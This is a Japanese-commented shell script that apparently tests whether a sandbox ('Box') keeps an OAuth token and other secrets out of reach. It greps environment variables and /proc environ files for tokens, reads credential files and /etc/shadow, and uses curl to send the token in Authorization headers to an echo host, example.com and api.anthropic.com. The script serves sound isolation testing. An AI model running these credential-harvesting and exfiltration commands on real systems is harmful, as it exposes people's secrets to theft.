# P1 試験スクリプト（Box の中、Box の Shell で実行される）
# 各試験は "== Tn" で始まる。トークンの判定は Box の外の p1-check.sh が行う。
# ここで表示する値は、Box の中から見える値そのもの（本物が漏れていれば出力に現れる）。

echo "== T1 環境変数の CLAUDE_CODE_OAUTH_TOKEN"
echo "value=${CLAUDE_CODE_OAUTH_TOKEN:-<unset>}"

echo "== T2 全環境変数（トークンらしき値を含む行）"
env | grep -iE 'token|key|secret|auth' || echo "(該当なし)"

echo "== T3 見えるプロセスと、その環境変数"
ls /proc | grep -E '^[0-9]+$' | tr '\n' ' '; echo
for f in /proc/[0-9]*/environ; do
  echo "-- $f"; cat "$f" 2>&1 | tr '\0' '\n' | grep -iE 'token|key|secret|auth' || true
done

echo "== T4 Box の外のファイルを読む"
for p in /home/dev/.claude.json /home/dev/.strands/box/profiles /home/dev/.strands/box/r /home/dev/.strands/box/storage /proc/1/environ /etc/shadow; do
  echo "-- $p"; ls -la "$p" 2>&1 | head -5; cat "$p" 2>&1 | head -3
done

echo "== T5 許可した宛先（echo:8080、資格情報なしの route）へ偽の値を付けて送る"
curl -s -m 10 -H "Authorization: Bearer ${CLAUDE_CODE_OAUTH_TOKEN}" -H "x-api-key: ${CLAUDE_CODE_OAUTH_TOKEN}" http://echo:8080/t5 2>&1 || echo "curl exit=$?"

echo "== T6 許可していない宛先（example.com）へ送る"
curl -s -m 10 -o /dev/null -w "http=%{http_code}\n" -H "Authorization: Bearer ${CLAUDE_CODE_OAUTH_TOKEN}" https://example.com/ 2>&1 || echo "curl exit=$?"

echo "== T7 api.anthropic.com へ、Authorization なしで送る（inject = always の確認）"
curl -s -m 15 -o /dev/null -w "http=%{http_code}\n" https://api.anthropic.com/api/claude_code/settings 2>&1 || echo "curl exit=$?"

echo "== T8 api.anthropic.com へ、偽の値を付けて送る"
curl -s -m 15 -o /dev/null -w "http=%{http_code}\n" -H "Authorization: Bearer ${CLAUDE_CODE_OAUTH_TOKEN}" https://api.anthropic.com/api/claude_code/settings 2>&1 || echo "curl exit=$?"

echo "== END"
